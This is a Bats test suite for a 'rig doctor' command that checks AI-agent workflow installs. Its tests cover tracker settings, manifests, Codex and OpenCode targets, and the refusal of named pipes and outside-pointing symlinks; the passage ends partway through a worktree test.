#!/usr/bin/env bats

load timeout

setup() {
  export CASE_DIR="$BATS_TEST_TMPDIR/project"
  export FAKE_BIN="$BATS_TEST_TMPDIR/bin"
  # Keep every check hermetic: global checks (for example global_brain_rules)
  # read ~/.claude, and a developer machine with a real install must not change
  # the result of a project-doctor test (#798 review).
  export HOME="$BATS_TEST_TMPDIR/home"
  mkdir -p "$HOME"
  mkdir -p "$CASE_DIR/bin" "$CASE_DIR/.rig/memory" "$CASE_DIR/.claude/commands" "$CASE_DIR/.git/info" "$FAKE_BIN"
  cp "$BATS_TEST_DIRNAME/../templates/project/bin/rig" "$CASE_DIR/bin/rig"
  cp "$BATS_TEST_DIRNAME/../templates/project/bin/rig-path.py" "$CASE_DIR/bin/rig-path.py"
  cp "$BATS_TEST_DIRNAME/../templates/project/bin/rig-sprint" "$CASE_DIR/bin/rig-sprint"
  cp "$BATS_TEST_DIRNAME/../templates/project/bin/rig-session-resolve.py" "$CASE_DIR/bin/rig-session-resolve.py"
  cp "$BATS_TEST_DIRNAME/../templates/project/bin/rig-snapshot.py" "$CASE_DIR/bin/rig-snapshot.py"
  cp "$BATS_TEST_DIRNAME/../templates/project/bin/rig-tracker-config.py" "$CASE_DIR/bin/rig-tracker-config.py"
  cp "$BATS_TEST_DIRNAME/../templates/global/bin/rig-vibe" "$CASE_DIR/bin/rig-vibe"
  chmod +x "$CASE_DIR/bin/rig" "$CASE_DIR/bin/rig-sprint" "$CASE_DIR/bin/rig-vibe"
  printf '{"hooks":{}}\n' > "$CASE_DIR/.claude/settings.json"
  printf 'issue-tracking: none\n' > "$CASE_DIR/CLAUDE.md"
  printf 'issue-tracking: github\nissue-tracking: linear\nissue-tracking: trello\nissue-tracking: gus\nissue-tracking: none\n' > "$CASE_DIR/.claude/commands/rig-task.md"
  cp "$CASE_DIR/.claude/commands/rig-task.md" "$CASE_DIR/.claude/commands/rig-ship.md"
  printf 'hash .claude/commands/rig-task.md\nhash .claude/commands/rig-ship.md\n' > "$CASE_DIR/.rig/memory/.rig-manifest"
  local launcher
  for launcher in "$CASE_DIR"/bin/*; do
    printf 'hash bin/%s\n' "${launcher##*/}" >> "$CASE_DIR/.rig/memory/.rig-manifest"
  done
  git -C "$CASE_DIR" init -q
  unset CODEX_THREAD_ID CLAUDE_CODE_SESSION_ID CODEX_HOME CLAUDE_CONFIG_DIR
}

teardown() {
  chmod -R u+rwX "$BATS_TEST_TMPDIR" 2>/dev/null || true
}

json_assert() {
  JSON_OUTPUT="$output" python3 -c "$1"
}

stub_gh_with_prs() {
  cat > "$FAKE_BIN/gh" <<'SH'
#!/usr/bin/env bash
if [[ "$1 $2" == "auth status" ]]; then exit 0; fi
if [[ "$1 $2" == "pr list" ]]; then printf '%s\n' "${FAKE_PR_PAYLOAD:-[]}"; exit 0; fi
exit 99
SH
  chmod +x "$FAKE_BIN/gh"
}

init_github_case() {
  printf 'issue-tracking: github\n' > "$CASE_DIR/CLAUDE.md"
  stub_gh_with_prs
  git -C "$CASE_DIR" config user.email test@example.com
  git -C "$CASE_DIR" config user.name Test
  git -C "$CASE_DIR" remote add origin git@github.com:example/project.git
  git -C "$CASE_DIR" add .
}

write_snapshot_chars() {
  python3 -c 'import sys; sys.stdout.write("x" * int(sys.argv[1]))' "$1" \
    > "$CASE_DIR/.rig/memory/CONTEXT_SNAPSHOT.md"
}

# Record Codex project trust the way the CLI does: the canonical project path
# under [projects."<path>"] in the user config (~/.codex/config.toml, or
# $CODEX_HOME/config.toml when set).
trust_codex_project() {
  local target="${1:-$CASE_DIR}" config="${CODEX_HOME:-$HOME/.codex}/config.toml" canonical
  mkdir -p "$(dirname "$config")"
  canonical="$(cd "$target" && pwd -P)"
  printf '\n[projects."%s"]\ntrust_level = "trusted"\n' "$canonical" >> "$config"
}

untrust_codex_project() {
  local target="${1:-$CASE_DIR}" config="${CODEX_HOME:-$HOME/.codex}/config.toml" canonical
  mkdir -p "$(dirname "$config")"
  canonical="$(cd "$target" && pwd -P)"
  printf '\n[projects."%s"]\ntrust_level = "untrusted"\n' "$canonical" >> "$config"
}

# The suite may shadow `codex` with a stub, so resolve a real CLI explicitly.
real_codex() {
  local dir candidate
  local IFS=:
  for dir in $PATH; do
    candidate="$dir/codex"
    if [ -x "$candidate" ] && "$candidate" --version 2>/dev/null | grep -q '^codex-cli '; then
      printf '%s\n' "$candidate"
      return 0
    fi
  done
  return 1
}

doctor_snapshot_assert() {
  DOCTOR_JSON="$DOCTOR_JSON" python3 -c '
import json, os, sys
check = next(x for x in json.loads(os.environ["DOCTOR_JSON"])["checks"] if x["name"] == "context_snapshot_size")
expected, needle = sys.argv[1], sys.argv[2]
assert check["state"] == expected, check
assert needle in check["detail"], check
print(check.get("fix", ""))
' "$1" "$2"
}

make_generated_skill() {
  local name="$1" skill_dir="$CASE_DIR/.agents/skills/$1"
  mkdir -p "$skill_dir/references"
  cp "$CASE_DIR/.claude/commands/$name.md" "$skill_dir/references/command.md"
  printf '%s\n' '---' "name: $name" \
    "description: Run The Rig $name workflow for this repository." '---' '' \
    "# $name" '' \
    'Follow the complete workflow in [the command reference](references/command.md).' \
    > "$skill_dir/SKILL.md"
  if [ -f "$CASE_DIR/.rig/memory/.rig-manifest" ]; then
    printf 'hash .agents/skills/%s/references/command.md\n' "$name" >> "$CASE_DIR/.rig/memory/.rig-manifest"
  fi
}

assert_bounded_doctor_rejects() {
  local path="$1"
  # The base is deliberately generous: a blocked FIFO open never returns, so
  # any finite budget still catches the hang, while doctor's startup alone has
  # measured ~3 s on a loaded macOS runner (#726). 30 s keeps the guard without
  # racing a healthy run; RIG_TEST_TIMEOUT_SCALE lifts it further on slow hosts.
  run python3 - "$CASE_DIR" "$path" "$BATS_TEST_DIRNAME/.." <<'PY'
import json, os, subprocess, sys
project, path, repo = sys.argv[1:]
sys.path.insert(0, os.path.join(repo, "tests", "lib"))
from rig_test_timeout import communicate
process = subprocess.Popen([project + "/bin/rig", "doctor", "--json"], cwd=project,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True,
                           start_new_session=True)
output, error = communicate(process, 30, "doctor blocked on " + path)
assert process.returncode == 1, (process.returncode, output, error)
checks = json.loads(output)["checks"]
unsafe = next(item for item in checks if item["name"] == "content_file_types")
assert unsafe["state"] == "fail" and path in unsafe["detail"], (path, unsafe)
PY
  if [ "$status" -ne 0 ]; then
    printf '%s\n' "$output" >&2
    return 1
  fi
}

@test "doctor refuses named pipes in every content-reading skill surface" {
  make_generated_skill rig-task
  make_generated_skill rig-ship
  mkdir -p "$CASE_DIR/.claude/skills/copied" "$CASE_DIR/.agents/skills/copied"
  printf 'source\n' > "$CASE_DIR/.claude/skills/copied/SKILL.md"
  printf 'mirror\n' > "$CASE_DIR/.agents/skills/copied/SKILL.md"
  local relative original
  for relative in .agents/skills/rig-task/SKILL.md \
                  .agents/skills/rig-task/references/command.md \
                  .claude/commands/rig-task.md \
                  .agents/skills/copied/SKILL.md \
                  .claude/skills/copied/SKILL.md \
                  .claude/settings.json; do
    original="$BATS_TEST_TMPDIR/original-content-file"
    mv "$CASE_DIR/$relative" "$original"
    mkfifo "$CASE_DIR/$relative"
    assert_bounded_doctor_rejects "$relative"
    rm "$CASE_DIR/$relative"
    mv "$original" "$CASE_DIR/$relative"
  done
}

@test "doctor parity repair returns a refusal instead of blocking on a named pipe" {
  make_generated_skill rig-task
  make_generated_skill rig-ship
  mv "$CASE_DIR/.agents/skills/rig-task/SKILL.md" "$BATS_TEST_TMPDIR/original-wrapper"
  mkfifo "$CASE_DIR/.agents/skills/rig-task/SKILL.md"
  run python3 - "$CASE_DIR" "$BATS_TEST_DIRNAME/.." <<'PY'
import json, os, subprocess, sys
project, repo = sys.argv[1:]
sys.path.insert(0, os.path.join(repo, "tests", "lib"))
from rig_test_timeout import communicate
process = subprocess.Popen([project + "/bin/rig", "doctor", "fix", "--check",
                            "codex_skill_parity", "--json"], cwd=project,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True,
                           start_new_session=True)
# 30 s is the same finite guard as assert_bounded_doctor_rejects (#726); a
# blocked FIFO open never returns, so a slower host cannot turn this into a
# product failure. RIG_TEST_TIMEOUT_SCALE lifts it further when needed.
output, error = communicate(process, 30,
                            "doctor parity repair blocked on a named pipe")
result = json.loads(output)
assert process.returncode == 3 and result["status"] == "refused", (process.returncode, result, error)
PY
  if [ "$status" -ne 0 ]; then
    printf '%s\n' "$output" >&2
    return 1
  fi
}

@test "named-pipe refusal returns inside the default harness budget" {
  # A blocked FIFO open never returns, so the guard is what fails such a
  # regression. Run with the scale deliberately unset: the default budget must
  # still be finite and the healthy refusal must land inside it, so a product
  # that opens the pipe without blocking never looks like a hang.
  make_generated_skill rig-task
  mv "$CASE_DIR/.claude/commands/rig-task.md" "$BATS_TEST_TMPDIR/original-command"
  mkfifo "$CASE_DIR/.claude/commands/rig-task.md"
  run env -u RIG_TEST_TIMEOUT_SCALE python3 - "$CASE_DIR" "$BATS_TEST_DIRNAME/.." <<'PY'
import os, subprocess, sys, time
project, repo = sys.argv[1:]
sys.path.insert(0, os.path.join(repo, "tests", "lib"))
import rig_test_timeout as guard
budget = guard.seconds(30)
assert budget == 30, budget
process = subprocess.Popen([project + "/bin/rig", "doctor", "--json"], cwd=project,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True,
                           start_new_session=True)
started = time.monotonic()
output, error = guard.communicate(process, 30, "doctor blocked on a named pipe")
elapsed = time.monotonic() - started
assert process.returncode == 1, (process.returncode, output, error)
assert '"content_file_types"' in output, output
# Any blocked read would have been killed at `budget`; a completed refusal is
# prompt relative to that finite default. Do not assert a tighter wall clock:
# process startup on a loaded runner is the variable this fix exists to absorb.
assert elapsed < budget, (elapsed, budget)
PY
  if [ "$status" -ne 0 ]; then
    printf '%s\n' "$output" >&2
    return 1
  fi
}

@test "the harness timeout scale cannot mask a real hang" {
  # The override is a multiplier, not an escape hatch: a seeded unbounded
  # process must still be killed, and an invalid scale must be refused rather
  # than silently disabling the guard.
  run env RIG_TEST_TIMEOUT_SCALE=2 python3 - "$BATS_TEST_DIRNAME/.." <<'PY'
import os, subprocess, sys, time
repo = sys.argv[1]
sys.path.insert(0, os.path.join(repo, "tests", "lib"))
import rig_test_timeout as guard
assert guard.seconds(4) == 8, guard.seconds(4)
process = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"],
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True,
                           start_new_session=True)
started = time.monotonic()
try:
    guard.communicate(process, 1, "seeded hang survived the scaled guard")
except AssertionError as error:
    assert "seeded hang" in str(error), error
else:
    raise SystemExit("scaled guard let a seeded hang finish")
assert time.monotonic() - started < 10
PY
  [ "$status" -eq 0 ]

  run env RIG_TEST_TIMEOUT_SCALE=0 python3 - "$BATS_TEST_DIRNAME/.." <<'PY'
import os, sys
sys.path.insert(0, os.path.join(sys.argv[1], "tests", "lib"))
import rig_test_timeout as guard
guard.seconds(4)
raise SystemExit("a scale below 1 was accepted")
PY
  [ "$status" -ne 0 ]
  [[ "$output" == *"RIG_TEST_TIMEOUT_SCALE must be a number >= 1"* ]] || return 1
}

@test "doctor refuses symlinked copied skill directories before reading outside content" {
  make_generated_skill rig-task
  make_generated_skill rig-ship
  mkdir -p "$BATS_TEST_TMPDIR/outside" "$CASE_DIR/.claude/skills" "$CASE_DIR/.agents/skills/copied"
  printf 'outside content\n' > "$BATS_TEST_TMPDIR/outside/SKILL.md"
  printf 'mirror content\n' > "$CASE_DIR/.agents/skills/copied/SKILL.md"
  ln -s "$BATS_TEST_TMPDIR/outside" "$CASE_DIR/.claude/skills/copied"
  run env RIG_DOCTOR_PARITY_PLAN=1 "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["content_file_types"]["state"]=="fail" and ".claude/skills/copied" in c["content_file_types"]["detail"] and "symlink" in c["content_file_types"]["detail"]; assert "b3V0c2lkZSBjb250ZW50Cg==" not in os.environ["JSON_OUTPUT"]'
}

@test "doctor names a copied skill FIFO even when file lists differ" {
  mkdir -p "$CASE_DIR/.claude/skills/copied" "$CASE_DIR/.agents/skills/copied"
  printf 'source\n' > "$CASE_DIR/.claude/skills/copied/SKILL.md"
  printf 'extra\n' > "$CASE_DIR/.agents/skills/copied/notes.md"
  mkfifo "$CASE_DIR/.agents/skills/copied/SKILL.md"
  assert_bounded_doctor_rejects ".agents/skills/copied/SKILL.md"
}

@test "healthy doctor emits one JSON object and succeeds" {
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  [ "$(printf '%s\n' "$output" | wc -l | tr -d ' ')" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); assert d["ok"] is True and d["command"] == "doctor"; c={x["name"]:x for x in d["checks"]}; assert all(c[n]["state"]=="skipped" for n in ("worktree_bootstrap","connector_declarations")); assert d["summary"]["skipped"] >= 2'

  run "$CASE_DIR/bin/rig" doctor
  [ "$status" -eq 0 ]
  [[ "$output" == *"PASS  rig_directory:"* ]] || return 1
  [[ "$output" == *"Rig doctor: healthy"* ]] || return 1
}

@test "doctor skips dependent tracker guidance when command sources are missing" {
  rm "$CASE_DIR/.claude/commands/rig-task.md" "$CASE_DIR/.claude/commands/rig-ship.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["claude_commands"]["state"]=="fail"; assert c["tracker_command_guidance"]["state"]=="skipped" and "task.md" in c["tracker_command_guidance"]["detail"]'
}

@test "doctor skips tracker-dependent checks when issue-tracking configuration is ambiguous" {
  printf 'issue-tracking: github\nissue-tracking: linear\n' > "$CASE_DIR/CLAUDE.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["issue_tracking"]["state"]=="fail"; assert all(c[n]["state"]=="skipped" for n in ("github_auth","tracker_command_guidance","recent_commit_references","recent_pr_references"))'
}

@test "doctor accepts a custom tracker and checks its commit references" {
  printf "issue-tracking: Jira # team\nissue-ref-pattern: '[A-Z]+-[0-9]+'\n" > "$CASE_DIR/CLAUDE.md"
  printf 'issue-ref-pattern:\n' >> "$CASE_DIR/.claude/commands/rig-task.md"
  printf 'issue-ref-pattern:\n' >> "$CASE_DIR/.claude/commands/rig-ship.md"
  git -C "$CASE_DIR" -c user.name=Test -c user.email=test@example.test -c core.hooksPath=/dev/null commit --allow-empty -qm 'feat: valid [APP-123]'
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["issue_tracking"]["state"]=="pass"; assert c["recent_commit_references"]["state"]=="pass"'
}

@test "Codex-only project does not fail checks for absent Claude artifacts" {
  rm -rf "$CASE_DIR/.claude"
  rm "$CASE_DIR/.rig/memory/.rig-manifest"
  printf '{"schema_version":1,"agents":["codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  mkdir -p "$CASE_DIR/.codex"
  printf '{"hooks":{}}\n' > "$CASE_DIR/.codex/hooks.json"
  printf 'project_doc_fallback_filenames = ["CLAUDE.md"]\n' > "$CASE_DIR/.codex/config.toml"
  trust_codex_project
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert all(c[n]["state"]=="skipped" for n in ("claude_commands","codex_skill_parity","tracker_command_guidance")); assert c["settings_json"]["state"]==c["codex_project_instructions"]["state"]=="pass"'
}

@test "OpenCode target metadata is valid and doctor reports unavailable lifecycle support" {
  printf '{"schema_version":1,"agents":["opencode"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  mkdir -p "$CASE_DIR/.opencode/plugins" "$CASE_DIR/.opencode/rig-guard"
  printf 'import { decide } from "../rig-guard/core.mjs"\n' \
    > "$CASE_DIR/.opencode/plugins/rig-guard.ts"
  printf 'export function decide() {}\n' > "$CASE_DIR/.opencode/rig-guard/core.mjs"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["install_targets"]["state"]=="pass"; assert c["opencode_capabilities"]["state"]=="advisory" and "global delivery and subagent control are unavailable" in c["opencode_capabilities"]["detail"] and "exact session resolution are reported separately" in c["opencode_capabilities"]["detail"]; assert c["opencode_guard_adapter"]["state"]=="advisory" and "pre-write enforcement" in c["opencode_guard_adapter"]["detail"]'
}

@test "#1219: doctor reports OpenCode retention evidence for opencode.jsonc" {
  printf '{"schema_version":1,"agents":["opencode"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  export XDG_CONFIG_HOME="$BATS_TEST_TMPDIR/xdg-jsonc"
  mkdir -p "$XDG_CONFIG_HOME/opencode"
  printf '{\n  // valid JSONC settings\n  "theme": "x",\n}\n' \
    > "$XDG_CONFIG_HOME/opencode/opencode.jsonc"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]
            if c["name"] == "transcript_retention")
expected = os.path.join(os.environ["XDG_CONFIG_HOME"], "opencode", "opencode.jsonc")
assert item["state"] == "advisory" and item["ok"] is True, item
assert item["detail"].endswith(expected + " present"), item["detail"]
assert "opencode.json absent" not in item["detail"], item["detail"]
assert "retention_days" not in item, item
'
}

@test "#1219: doctor reports absent OpenCode retention evidence using default path" {
  printf '{"schema_version":1,"agents":["opencode"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  export XDG_CONFIG_HOME="$BATS_TEST_TMPDIR/xdg-absent"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]
            if c["name"] == "transcript_retention")
expected = os.path.join(os.environ["XDG_CONFIG_HOME"], "opencode", "opencode.json")
assert item["state"] == "advisory" and item["ok"] is True, item
assert item["detail"].endswith(expected + " absent"), item["detail"]
assert "opencode.jsonc" not in item["detail"], item["detail"]
assert "retention_days" not in item, item
'
}

@test "#1219: doctor prefers OpenCode opencode.json when both settings files exist" {
  printf '{"schema_version":1,"agents":["opencode"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  export XDG_CONFIG_HOME="$BATS_TEST_TMPDIR/xdg-both"
  mkdir -p "$XDG_CONFIG_HOME/opencode"
  printf '{}\n' > "$XDG_CONFIG_HOME/opencode/opencode.json"
  printf '{"theme": "x"}\n' > "$XDG_CONFIG_HOME/opencode/opencode.jsonc"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]
            if c["name"] == "transcript_retention")
expected = os.path.join(os.environ["XDG_CONFIG_HOME"], "opencode", "opencode.json")
assert item["state"] == "advisory" and item["ok"] is True, item
assert item["detail"].endswith(expected + " present"), item["detail"]
assert "opencode.jsonc" not in item["detail"], item["detail"]
assert "retention_days" not in item, item
'
}

@test "doctor fails when the guard is manifest-recorded but its files are missing" {
  printf '{"schema_version":1,"agents":["opencode"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  printf 'hash .opencode/plugins/rig-guard.ts\nhash .opencode/rig-guard/core.mjs\n' >> "$CASE_DIR/.rig/memory/.rig-manifest"
  python3 - "$CASE_DIR" <<'PY'
import json, sys
from pathlib import Path
project = Path(sys.argv[1])
entries = {}
for rel in (".opencode/plugins/rig-guard.ts", ".opencode/rig-guard/core.mjs"):
    entries[rel] = {"owner": "rig", "source": "opencode-native",
                    "provider": "opencode", "type": "file",
                    "sha256": "deadbeef"}
(project / ".rig/memory/.rig-manifest.json").write_text(
    json.dumps({"schema_version": 1, "entries": entries}))
PY
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["opencode_guard_adapter"]["state"]=="fail" and "missing pre-write enforcement adapter" in c["opencode_guard_adapter"]["detail"]'
}

@test "legacy manifest requires Claude settings when target metadata is absent or malformed" {
  rm "$CASE_DIR/.claude/settings.json"
  printf 'hash .claude/settings.json\nhash .claude/commands/rig-task.md\nhash .claude/commands/rig-ship.md\n' > "$CASE_DIR/.rig/memory/.rig-manifest"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["settings_json"]["state"]=="fail" and ".claude/settings.json" in c["settings_json"]["detail"]; assert c["claude_commands"]["state"]=="pass"'

  printf '{broken\n' > "$CASE_DIR/.rig/install-targets.json"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["settings_json"]["state"]=="fail" and ".claude/settings.json" in c["settings_json"]["detail"]'
}

@test "invalid install-target metadata fails without treating Codex as unselected" {
  local payload
  for payload in '{broken' '{"schema_version":1,"agents":["unknown"]}' '{"schema_version":1,"agents":null}' '{"schema_version":1,"agents":7}' '{"agents":[]}'; do
    printf '%s\n' "$payload" > "$CASE_DIR/.rig/install-targets.json"
    run env CODEX_THREAD_ID=doctor-thread "$CASE_DIR/bin/rig" doctor --json
    [ "$status" -eq 1 ]
    [[ "$output" != *"Traceback"* ]] || return 1
    json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["install_targets"]["state"]=="fail"; assert all(c[n]["state"]=="skipped" and "valid install-target" in c[n]["detail"] for n in ("codex_project_instructions","codex_project_target_runtime","codex_session_runtime"))'
  done
}

@test "Codex target without either manifest keeps source parity but leaves inventory advisory" {
  printf '{"schema_version":1,"agents":["codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  rm "$CASE_DIR/.rig/memory/.rig-manifest"
  make_generated_skill rig-task
  make_generated_skill rig-ship
  mkdir -p "$CASE_DIR/.codex"
  printf 'project_doc_fallback_filenames = ["CLAUDE.md"]\n' > "$CASE_DIR/.codex/config.toml"
  trust_codex_project
  mkdir -p "$CASE_DIR/.agents/skills/extra"
  printf 'extra\n' > "$CASE_DIR/.agents/skills/extra/SKILL.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["codex_skill_parity"]["state"]=="advisory" and "inventory" in c["codex_skill_parity"]["detail"]'

  printf '\nPARITY-DRIFT-CANARY\n' >> "$CASE_DIR/.agents/skills/rig-task/references/command.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["codex_skill_parity"]["state"]=="fail" and "task" in c["codex_skill_parity"]["detail"]'
}

@test "absent target metadata and manifests leave extra Codex inventory unverified" {
  make_generated_skill rig-task
  make_generated_skill rig-ship
  rm "$CASE_DIR/.rig/memory/.rig-manifest"
  mkdir -p "$CASE_DIR/.agents/skills/rig-status/references"
  printf '%s\n' '---' 'name: rig-status' '---' > "$CASE_DIR/.agents/skills/rig-status/SKILL.md"
  printf 'status\n' > "$CASE_DIR/.agents/skills/rig-status/references/command.md"

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["codex_skill_parity"]["state"]=="advisory" and "inventory" in c["codex_skill_parity"]["detail"]'

  printf '\nPARITY-DRIFT-CANARY\n' >> "$CASE_DIR/.agents/skills/rig-task/references/command.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["codex_skill_parity"]["state"]=="fail" and "task" in c["codex_skill_parity"]["detail"]'
}

@test "a malformed manifest skips checks that depend on its entries" {
  printf 'hash .claude/commands/ghost-in-flat.md\n' >> "$CASE_DIR/.rig/memory/.rig-manifest"
  printf '{bad\n' > "$CASE_DIR/.rig/memory/.rig-manifest.json"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["manifest_mode_hash"]["state"]=="fail"; assert c["stale_manifest_entries"]["state"]=="skipped" and "manifest" in c["stale_manifest_entries"]["detail"]'
}

@test "doctor validates connector declarations without claiming session callability" {
  mkdir -p "$CASE_DIR/.rig/connectors"
  cp "$BATS_TEST_DIRNAME/../templates/project/.rig/connectors/skill-dependencies.v1.json" "$CASE_DIR/.rig/connectors/skill-dependencies.v1.json"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="connector_declarations"); assert c["ok"] and "session evidence required" in c["detail"]'
  printf '{bad\n' > "$CASE_DIR/.rig/connectors/skill-dependencies.v1.json"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
}

@test "invalid settings and missing manifest command fail diagnostically" {
  printf '{bad\n' > "$CASE_DIR/.claude/settings.json"
  rm "$CASE_DIR/.claude/commands/rig-ship.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); failed={x["name"] for x in d["checks"] if not x["ok"]}; assert {"settings_json","claude_commands"} <= failed'
  [ "$(find "$CASE_DIR" -name '*.bak' -o -name '*.tmp' | wc -l | tr -d ' ')" -eq 0 ]
}

@test "stealth path validates exclusions and future Codex paths only when detected" {
  local external="$BATS_TEST_TMPDIR/external-rig"
  mkdir -p "$external/memory" "$CASE_DIR/.agents/skills/task" "$CASE_DIR/.agents/skills/rig-ship"
  cp "$CASE_DIR/.rig/memory/.rig-manifest" "$external/memory/.rig-manifest"
  printf '%s\n' "$external" > "$CASE_DIR/.rigpath"
  printf 'CLAUDE.md\nPROJECT_BRIEF.md\n.claude/\n.rigpath\n' > "$CASE_DIR/.git/info/exclude"
  make_generated_skill rig-task
  make_generated_skill rig-ship
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert not c["stealth_exclusions"]["ok"] and ".agents" in c["stealth_exclusions"]["detail"]; assert c["codex_skill_parity"]["ok"]'
  printf '.agents/\n' >> "$CASE_DIR/.git/info/exclude"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
}

@test "linked stealth worktree doctor reports and bootstrap repairs without overwriting" {
  local external="$BATS_TEST_TMPDIR/external-rig"
  local linked="$BATS_TEST_TMPDIR/linked"
  mkdir -p "$external/memory"
  cp "$CASE_DIR/.rig/memory/.rig-manifest" "$external/memory/.rig-manifest"
  printf '%s\n' "$external" > "$CASE_DIR/.rigpath"
  printf 'CLAUDE.md\nPROJECT_BRIEF.md\n.claude/\n.rigpath\n.gitleaks.toml\nbin/rig\n' > "$CASE_DIR/.git/info/exclude"
  printf 'secret config\n' > "$CASE_DIR/.gitleaks.toml"
  printf 'seed\n' > "$CASE_DIR/README.md"
  git -C "$CASE_DIR" config user.email test@example.com
  git -C "$CASE_DIR" config user.name Test
  git -C "$CASE_DIR" add README.md
  git -C "$CASE_DIR" commit -qm seed
  git -C "$CASE_DIR" worktree add -q -b linked-test "$linked"

  run bash -c "cd '$linked' && '$CASE_DIR/bin/rig' doctor --json"
  [ "$status" -eq 1 ]
  [[ "$output" == *"worktree bootstrap"* ]] || return 1
  printf 'linked customization\nissue-tracking: none\n' > "$linked/CLAUDE.md"

  run bash -c "cd '$linked' && '$CASE_DIR/bin/rig' doctor fix --check worktree_bootstrap --json"
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); assert d["status"]=="preview" and d["check"]=="worktree_bootstrap" and "worktree bootstrap" in d["command"]'
  [ ! -e "$linked/.rigpath" ]
  run bash -c "cd '$linked' && '$CASE_DIR/bin/rig' doctor fix --check manifest_mode_hash --confirm --json"
  [ "$status" -eq 64 ]
  [ ! -e "$linked/.rigpath" ]
  run bash -c "cd '$linked' && '$CASE_DIR/bin/rig' doctor fix --check worktree_bootstrap --confirm --json"
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); assert d["status"]=="applied" and d["check"]=="worktree_bootstrap"'
  grep -q '^linked customization$' "$linked/CLAUDE.md"
  [ -f "$linked/.rigpath" ]
  [ -x "$linked/bin/rig" ]
  [ -x "$linked/bin/rig-sprint" ]
  [ -f "$linked/.claude/settings.json" ]
  [ -f "$linked/.gitleaks.toml" ]

  run bash -c "cd '$linked' && '$linked/bin/rig' doctor --json"
  [ "$status" -eq 0 ]
